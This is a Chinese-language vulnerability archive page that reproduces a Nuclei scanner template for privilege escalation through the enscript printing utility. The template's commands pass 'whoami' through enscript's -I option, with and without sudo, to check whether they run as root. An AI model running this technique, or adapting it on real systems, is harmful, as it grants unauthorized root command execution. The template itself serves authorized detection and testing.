---
title: 'privesc-enscript: enscript - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: enscript
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-enscript.yaml
biupoc_url: https://poc.biu.life/ti/0GsuzTEcpCPHXClBmo7gxkSyd5c8yqbPH-JzAOtvrWjZAFEpQ0SMs4rvv0vwztfKm4TNiHV25EHXZmmhwRfeYrY
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-enscript.yaml
- https://mygit.osfipin.com/release/139076779
- https://nuclei-templates.com/vulnerability/dast/
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://github.com/projectdiscovery/nuclei-templates
---

# privesc-enscript: enscript - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0GsuzTEcpCPHXClBmo7gxkSyd5c8yqbPH-JzAOtvrWjZAFEpQ0SMs4rvv0vwztfKm4TNiHV25EHXZmmhwRfeYrY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：enscript
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

enscript is a command-line tool used for converting text files to PostScript format for printing. It provides various options for formatting and manipulating the output, making it a useful tool for generating high-quality printed documents from text files.

## PoC

```yaml
id: privesc-enscript

info:
  name: enscript - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    enscript is a command-line tool used for converting text files to PostScript format for printing. It provides various options for formatting and manipulating the output, making it a useful tool for generating high-quality printed documents from text files.
  reference:
    - https://gtfobins.github.io/gtfobins/enscript/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,enscript,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      enscript /dev/null -qo /dev/null -I 'whoami >&2'

  - engine:
      - sh
      - bash
    source: |
      sudo enscript /dev/null -qo /dev/null -I 'whoami >&2'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4b0a004830460221008e673256bc2cf9f2924befc90a39f29f5c2d789b308d7e87dd705c8babba23a5022100ffa0c77b8d3d76a50f42527876da3d2220943da10c01d190ca44f80e63916795:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-enscript-enscript-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-enscript-enscript-privilege-escalation.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-enscript.yaml
- https://mygit.osfipin.com/release/139076779
- https://nuclei-templates.com/vulnerability/dast/
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://github.com/projectdiscovery/nuclei-templates
